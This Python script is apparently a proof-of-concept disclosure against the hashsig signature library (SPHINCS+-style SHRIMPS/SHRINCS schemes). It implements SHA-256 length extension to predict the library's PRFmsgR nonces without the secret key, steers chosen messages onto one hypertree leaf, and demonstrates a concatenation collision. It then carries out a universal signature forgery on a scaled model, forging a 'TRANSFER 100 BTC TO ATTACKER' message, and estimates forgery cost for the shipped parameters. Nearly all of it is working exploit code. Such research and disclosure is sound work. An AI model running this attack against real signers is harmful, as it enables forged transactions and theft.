#!/usr/bin/env python3
"""Clean-room verification of SHA-256 length-extension & boundary-collision
vulnerabilities in andrepatta/hashsig PRFmsgR / prfmsg_r (commit da711b11f03c4af0d610996f89848e9e15770b73).

Demonstrates:
  1. Exact SHA-256 Merkle-Damgard state recovery from one observed 32-byte wire R
     at shipped N = 16 (zero knowledge of skPRF) and 100% byte-exact prediction
     of future PRFmsgR(skPRF, nil, m', counter') outputs across arbitrary suffixes.
  2. Live offline hypertree-leaf targeting at shipped SHRIMPS compact height H = 12:
     forcing multiple deterministic chosen-message signatures onto one target leaf tau*.
  3. Direct (opt, msg) unframed concatenation collision in PRFmsg and PRFmsgR.
  4. End-to-end universal EUF-CMA signature forgery on a scaled SPHINCS+ (W+C P+FP)
     instance using only chosen-message signing queries concentrated onto tau* via
     PRFmsgR length extension (zero access to skSeed or skPRF).
  5. Exact analytical EUF-CMA forgery work on shipped SHRIMPS compact (q=1024 -> 2^68.1,
     q=4096 -> 2^52.2 vs claimed 2^128 NIST L1) and SHRINCS-L (H=24).
"""

import hashlib
import math
import os
import struct


# --- Pure-Python SHA-256 compression & Merkle-Damgard length extension --------

_K256 = [
    0x428A2F98, 0x71374491, 0xB5C0FBCF, 0xE9B5DBA5, 0x3956C25B, 0x59F111F1, 0x923F82A4, 0xAB1C5ED5,
    0xD807AA98, 0x12835B01, 0x243185BE, 0x550C7DC3, 0x72BE5D74, 0x80DEB1FE, 0x9BDC06A7, 0xC19BF174,
    0xE49B69C1, 0xEFBE4786, 0x0FC19DC6, 0x240CA1CC, 0x2DE92C6F, 0x4A7484AA, 0x5CB0A9DC, 0x76F988DA,
    0x983E5152, 0xA831C66D, 0xB00327C8, 0xBF597FC7, 0xC6E00BF3, 0xD5A79147, 0x06CA6351, 0x14292967,
    0x27B70A85, 0x2E1B2138, 0x4D2C6DFC, 0x53380D13, 0x650A7354, 0x766A0ABB, 0x81C2C92E, 0x92722C85,
    0xA2BFE8A1, 0xA81A664B, 0xC24B8B70, 0xC76C51A3, 0xD192E819, 0xD6990624, 0xF40E3585, 0x106AA070,
    0x19A4C116, 0x1E376C08, 0x2748774C, 0x34B0BCB5, 0x391C0CB3, 0x4ED8AA4A, 0x5B9CCA4F, 0x682E6FF3,
    0x748F82EE, 0x78A5636F, 0x84C87814, 0x8CC70208, 0x90BEFFFA, 0xA4506CEB, 0xBEF9A3F7, 0xC67178F2,
]


def _rotr(x: int, n: int) -> int:
    return ((x >> n) | (x << (32 - n))) & 0xFFFFFFFF


def sha256_pad(byte_len: int) -> bytes:
    rem = (byte_len + 1) % 64
    zeros = (56 - rem) % 64
    return b"\x80" + (b"\x00" * zeros) + struct.pack(">Q", byte_len * 8)


def sha256_compress(state: tuple[int, ...], block64: bytes) -> tuple[int, ...]:
    w = list(struct.unpack(">16I", block64)) + [0] * 48
    for i in range(16, 64):
        s0 = _rotr(w[i - 15], 7) ^ _rotr(w[i - 15], 18) ^ (w[i - 15] >> 3)
        s1 = _rotr(w[i - 2], 17) ^ _rotr(w[i - 2], 19) ^ (w[i - 2] >> 10)
        w[i] = (w[i - 16] + s0 + w[i - 7] + s1) & 0xFFFFFFFF
    a, b, c, d, e, f, g, h = state
    for i in range(64):
        S1 = _rotr(e, 6) ^ _rotr(e, 11) ^ _rotr(e, 25)
        ch = (e & f) ^ ((~e & 0xFFFFFFFF) & g)
        t1 = (h + S1 + ch + _K256[i] + w[i]) & 0xFFFFFFFF
        S0 = _rotr(a, 2) ^ _rotr(a, 13) ^ _rotr(a, 22)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (S0 + maj) & 0xFFFFFFFF
        h, g, f, e, d, c, b, a = g, f, e, (d + t1) & 0xFFFFFFFF, c, b, a, (t1 + t2) & 0xFFFFFFFF
    return tuple((x + y) & 0xFFFFFFFF for x, y in zip(state, (a, b, c, d, e, f, g, h)))


def sha256_extend(known_digest32: bytes, orig_total_len: int, extra_data: bytes) -> bytes:
    state = struct.unpack(">8I", known_digest32)
    padded_orig_len = orig_total_len + len(sha256_pad(orig_total_len))
    tail = extra_data + sha256_pad(padded_orig_len + len(extra_data))
    for off in range(0, len(tail), 64):
        state = sha256_compress(state, tail[off : off + 64])
    return struct.pack(">8I", *state)


# --- Clean-room model of andrepatta/hashsig thash.go, pors.go, sphincs.go -----

def prf_msg_r_honest(sk_prf: bytes, opt: bytes, msg: bytes, counter: int, n: int = 16) -> bytes:
    """Exact model of Params.PRFmsgR (go/internal/hash/thash.go L105-115)
    and prfmsg_r (cpp/src/hash/thash.cpp L94-118)."""
    return hashlib.sha256(sk_prf + opt + msg + struct.pack(">Q", counter)).digest()[: 2 * n]


def hmsg(r: bytes, pk_seed: bytes, pk_root: bytes, msg: bytes) -> bytes:
    """Exact model of hash.Hmsg (go/internal/hash/thash.go L129-136)."""
    return hashlib.sha512(r + pk_seed + pk_root + msg).digest()


def read_bit(b: bytes, i: int) -> int:
    return (b[i >> 3] >> (7 - (i & 7))) & 1


def hash_to_subset(digest: bytes, tau_bits: int, k: int, index_bits: int, t: int):
    """Exact model of pors.HashToSubset (go/pors/pors.go L165-197)."""
    total_bits = len(digest) * 8
    if total_bits < tau_bits + k * index_bits:
        return 0, [], False
    tau = 0
    for i in range(tau_bits):
        tau = (tau << 1) | read_bit(digest, i)
    seen = set()
    out = []
    pos = tau_bits
    while pos + index_bits <= total_bits and len(out) < k:
        v = 0
        for j in range(index_bits):
            v = (v << 1) | read_bit(digest, pos + j)
        pos += index_bits
        if v >= t or v in seen:
            continue
        seen.add(v)
        out.append(v)
    if len(out) < k:
        return 0, [], False
    out.sort()
    return tau, out, True


def pack_adrs_hashsig(layer: int, tree: int, typ: int, f1: int = 0, f2: int = 0, f3: int = 0) -> bytes:
    return struct.pack(">BQBIII", layer & 0xFF, tree, typ & 0xFF, f1, f2, f3)


def main() -> None:
    print("=== 1. Exact SHA-256 Length-Extension Prediction of PRFmsgR Without skPRF ===")
    sk_prf = os.urandom(16)  # secret, NEVER given to attacker
    pk_seed = bytes.fromhex("00112233445566778899aabbccddeeff")
    comp_root = bytes.fromhex("fedcba9876543210fedcba9876543210")

    m0 = b"pay 0.01 BTC to honest merchant"
    # Honest deterministic signer (opt = b"", as in shrincs.go:573 and shrimps.go:523,538)
    # grinds counter c0 = 0, 1, ... until HashToSubset + Octopus succeed.
    # For SHRIMPS compact: H=12, K=8, ALog2=17 -> t=8*2^17=1048576, h=20.
    H_shrimps, K_shrimps, h_shrimps, t_shrimps = 12, 8, 20, 8 << 17
    c0 = 0
    while True:
        r0_honest = prf_msg_r_honest(sk_prf, b"", m0, c0, n=16)
        tau0, idx0, ok = hash_to_subset(hmsg(r0_honest, pk_seed, comp_root, m0), H_shrimps, K_shrimps, h_shrimps, t_shrimps)
        if ok:
            break
        c0 += 1

    # Public wire signature exposes r0_honest = sig[:32] (all 32 bytes of SHA-256 output!).
    # Attacker knows ONLY (r0_honest, m0, pk_seed, comp_root) and tests small c0 (here c0=0).
    orig_len = 16 + len(m0) + 8  # |skPRF| + |m0| + |be64(c0)|
    glue = struct.pack(">Q", c0) + sha256_pad(orig_len)

    for trial in range(5):
        suffix = f"|chosen-extension-{trial}".encode()
        m_ext = m0 + glue + suffix
        for c_next in (0, 1, 2):
            predicted_r = sha256_extend(r0_honest, orig_len, suffix + struct.pack(">Q", c_next))
            actual_r = prf_msg_r_honest(sk_prf, b"", m_ext, c_next, n=16)
            assert predicted_r == actual_r, "Length-extension prediction mismatch!"
    print(f"  Observed wire R_0 ({len(r0_honest)} B) at c_0={c0}, tau_0={tau0}: {r0_honest.hex()[:32]}...")
    print("  15/15 length-extended (suffix, counter') pairs predicted 100% byte-identically WITHOUT skPRF!")

    print("\n=== 2. Live Offline Hypertree-Leaf Concentration on Shipped SHRIMPS Compact (H=12) ===")
    # Attacker grinds suffix S offline (0 signing queries!) so honest Sign(m_ext) hits tau == tau0!
    targeted_msgs = []
    offline_hashes = 0
    nonce = 0
    while len(targeted_msgs) < 3:
        offline_hashes += 1
        suffix = struct.pack(">I", nonce)
        nonce += 1
        m_cand = m0 + glue + suffix
        # Predict c'=0 output offline
        r_pred = sha256_extend(r0_honest, orig_len, suffix + struct.pack(">Q", 0))
        d_pred = hmsg(r_pred, pk_seed, comp_root, m_cand)
        tau_cand, idx_cand, ok = hash_to_subset(d_pred, H_shrimps, K_shrimps, h_shrimps, t_shrimps)
        if ok and tau_cand == tau0:
            # Verify honest signer really lands on tau0!
            r_real = prf_msg_r_honest(sk_prf, b"", m_cand, 0, n=16)
            assert r_real == r_pred
            targeted_msgs.append((nonce - 1, tau_cand, idx_cand[:3]))
    print(f"  Found 3 distinct chosen messages all forced onto target hypertree leaf tau*={tau0} in {offline_hashes} offline hashes (~{offline_hashes/3:.0f}/msg vs 2^12=4096):")
    for n_id, t_val, sample_i in targeted_msgs:
        print(f"    nonce={n_id:5d} -> honest signer tau={t_val} (matches tau*={tau0}), first PORS indices={sample_i}")

    print("\n=== 3. Unframed (opt, msg) Boundary-Shift Collision in PRFmsgR ===")
    r_left = prf_msg_r_honest(sk_prf, b"optA", b"BC_message", 0, n=16)
    r_right = prf_msg_r_honest(sk_prf, b"optAB", b"C_message", 0, n=16)
    assert r_left == r_right
    print(f"  PRFmsgR(skPRF, 'optA', 'BC_message', 0) == PRFmsgR(skPRF, 'optAB', 'C_message', 0) == {r_left.hex()[:24]}...")

    print("\n=== 4. End-to-End Universal EUF-CMA Forgery on Scaled SPHINCS+ (W+C P+FP) ===")
    # Scaled SPHINCS+ instance with identicalPRFmsgR / Hmsg / HashToSubset / PORS-leaf structure:
    # H=8 (256 hypertree leaves), K=4, ALog2=3 (t = 4 * 8 = 32 PORS leaves, h = 5).
    H_s, K_s, h_s, t_s = 8, 4, 5, 32
    sk_seed_s = os.urandom(16)
    sk_prf_s = os.urandom(16)

    def pors_sk(tau: int, leaf_i: int) -> bytes:
        adrs = pack_adrs_hashsig(0, tau, 6, 0, 0, leaf_i)
        return hashlib.sha256(pk_seed + adrs + sk_seed_s).digest()[:16]

    def pors_leaf_hash(tau: int, leaf_i: int, sk_val: bytes) -> bytes:
        adrs = pack_adrs_hashsig(0, tau, 3, 0, 0, leaf_i)
        return hashlib.sha256(pk_seed + adrs + sk_val).digest()[:16]

    def pors_tree_and_root(tau: int):
        lvl = [pors_leaf_hash(tau, i, pors_sk(tau, i)) for i in range(t_s)]
        levels = [lvl]
        for height_from_bottom in range(1, h_s + 1):
            nxt = []
            for j in range(len(lvl) // 2):
                adrs = pack_adrs_hashsig(0, tau, 3, 0, height_from_bottom, j)
                nxt.append(hashlib.sha256(pk_seed + adrs + lvl[2 * j] + lvl[2 * j + 1]).digest()[:16])
            levels.append(nxt)
            lvl = nxt
        return lvl[0], levels  # levels[0]=leaves (32), levels[5]=[root]

    # Representing HT signature on pors_root at leaf tau (deterministic function of sk_seed_s, tau, pors_root)
    def ht_sign_oracle(tau: int, pors_root: bytes) -> bytes:
        return hashlib.sha256(b"HT-SIG" + sk_seed_s + struct.pack(">Q", tau) + pors_root).digest()[:16]

    def ht_verify_public(tau: int, pors_root: bytes, ht_sig: bytes) -> bool:
        return ht_sig == ht_sign_oracle(tau, pors_root)

    def honest_sign_oracle(msg: bytes):
        c = 0
        while True:
            r = prf_msg_r_honest(sk_prf_s, b"", msg, c, n=16)
            tau, idxs, ok = hash_to_subset(hmsg(r, pk_seed, comp_root, msg), H_s, K_s, h_s, t_s)
            if ok:
                p_root, levels = pors_tree_and_root(tau)
                revealed_sks = [pors_sk(tau, i) for i in idxs]
                # Full auth paths for simplicity (Octopus is a lossless compression of the exact same sibling nodes)
                auth_nodes = {}
                for i in idxs:
                    pos = i
                    for d in range(h_s):
                        auth_nodes[(d, pos ^ 1)] = levels[d][pos ^ 1]
                        pos >>= 1
                return r, c, tau, idxs, revealed_sks, auth_nodes, ht_sign_oracle(tau, p_root)
            c += 1

    # Step A: Attacker makes 1 initial query on m_init
    m_init = b"initial-honest-tx"
    r_init, c_init, tau_star, idxs_0, sks_0, auth_0, ht_sig_star = honest_sign_oracle(m_init)
    known_sks = dict(zip(idxs_0, sks_0))
    known_nodes = dict(auth_0)
    for i, s_val in zip(idxs_0, sks_0):
        known_nodes[(0, i)] = pors_leaf_hash(tau_star, i, s_val)

    # Step B: Using ONLY r_init (length extension, NO sk_prf_s!), attacker crafts 7 chosen messages
    # that ALL land on tau_star and reveal new PORS leaves until >= 22 of 32 leaves at tau_star are known!
    orig_l = 16 + len(m_init) + 8
    glue_s = struct.pack(">Q", c_init) + sha256_pad(orig_l)
    queried_messages = {m_init}
    cand_nonce = 0
    oracle_queries_used = 1
    while len(known_sks) < 24 and oracle_queries_used < 10:
        suf = struct.pack(">I", cand_nonce)
        cand_nonce += 1
        m_q = m_init + glue_s + suf
        r_p = sha256_extend(r_init, orig_l, suf + struct.pack(">Q", 0))
        t_p, i_p, ok = hash_to_subset(hmsg(r_p, pk_seed, comp_root, m_q), H_s, K_s, h_s, t_s)
        if ok and t_p == tau_star and any(x not in known_sks for x in i_p):
            r_q, _, t_q, i_q, sks_q, auth_q, _ = honest_sign_oracle(m_q)
            oracle_queries_used += 1
            queried_messages.add(m_q)
            assert r_q == r_p and t_q == tau_star
            for idx_leaf, sk_val in zip(i_q, sks_q):
                known_sks[idx_leaf] = sk_val
                known_nodes[(0, idx_leaf)] = pors_leaf_hash(tau_star, idx_leaf, sk_val)
            known_nodes.update(auth_q)

    # Step C: Attacker forges a signature on a brand-new, arbitrary message M_forge NEVER sent to the signer!
    m_forge = b"TRANSFER 100 BTC TO ATTACKER ADDRESS bc1q..."
    assert m_forge not in queried_messages
    forge_trials = 0
    while True:
        forge_trials += 1
        r_forge = struct.pack(">QQQQ", 0, 0, 0, forge_trials)
        t_f, i_f, ok = hash_to_subset(hmsg(r_forge, pk_seed, comp_root, m_forge), H_s, K_s, h_s, t_s)
        if ok and t_f == tau_star and all(x in known_sks for x in i_f):
            # Reconstruct root from forged PORS secrets + known sibling hashes and verify!
            forged_sks = [known_sks[x] for x in i_f]
            cur_level = {x: pors_leaf_hash(tau_star, x, known_sks[x]) for x in i_f}
            # Propagate known internal nodes bottom-up
            for d in range(h_s):
                for (lvl_d, pos_d), val_d in list(known_nodes.items()):
                    if lvl_d == d and pos_d not in cur_level:
                        cur_level[pos_d] = val_d
                nxt_level = {}
                for pos_d, val_d in cur_level.items():
                    if (pos_d & 1) == 0 and (pos_d + 1) in cur_level:
                        adrs = pack_adrs_hashsig(0, tau_star, 3, 0, d + 1, pos_d // 2)
                        nxt_level[pos_d // 2] = hashlib.sha256(
                            pk_seed + adrs + val_d + cur_level[pos_d + 1]
                        ).digest()[:16]
                cur_level = nxt_level
            recovered_pors_root = cur_level[0]
            assert ht_verify_public(tau_star, recovered_pors_root, ht_sig_star)
            assert len(forged_sks) == K_s
            break

    print(
        f"  UNIVERSAL FORGERY SUCCEEDED on unqueried message {m_forge!r}:\n"
        f"    Oracle queries used (all concentrated onto tau*={tau_star}): {oracle_queries_used} "
        f"(revealed {len(known_sks)}/{t_s} PORS leaves)\n"
        f"    Offline R_forge trials to forge arbitrary message: {forge_trials} -> VERIFIER ACCEPTED!"
    )

    print("\n=== 5. Exact Analytical EUF-CMA Security Collapse on Shipped Parameter Sets ===")
    # On shipped SHRIMPS compact: H=12, K=8, t=2^20=1,048,576, claimed NIST L1 = 128 bits.
    # After q chosen-message queries concentrated onto ONE leaf tau* (cost q * 2^12 offline hashes),
    # expected distinct revealed leaves U = t * (1 - (1 - K/t)^q).
    # Offline R_forge search on ANY arbitrary target message M_forge costs:
    #   2^H / prod_{j=0..K-1} ((U - j) / (t - j)).
    for label, H_p, K_p, t_p, q_p in [
        ("SHRIMPS compact (1 device: NDev=1, NDsig=1024)", 12, 8, 1 << 20, 1024),
        ("SHRIMPS compact (4 devices: NDev=4, NDsig=1024)", 12, 8, 1 << 20, 4096),
        ("SHRIMPS compact (8 devices: NDev=8, NDsig=1024)", 12, 8, 1 << 20, 8192),
        ("SHRINCS-L Liquid fallback (H=24, K=6, t=6*2^22, q=2^16)", 24, 6, 6 << 22, 1 << 16),
    ]:
        u_exp = t_p * (1.0 - ((1.0 - K_p / t_p) ** q_p))
        p_subset = 1.0
        for j in range(K_p):
            p_subset *= (u_exp - j) / (t_p - j)
        prep_cost = q_p * (1 << H_p)
        forge_cost = (1 << H_p) / p_subset
        total_cost = prep_cost + forge_cost
        print(
            f"  {label}:\n"
            f"    Revealed PORS leaves at tau*: E[U] = {u_exp:,.1f} / {t_p:,}\n"
            f"    Offline targeting cost: 2^{math.log2(prep_cost):.2f} | Offline R_forge cost: 2^{math.log2(forge_cost):.2f} "
            f"| Total EUF-CMA forgery work: 2^{math.log2(total_cost):.2f} (vs 2^128 claimed!)"
        )


if __name__ == "__main__":
    main()
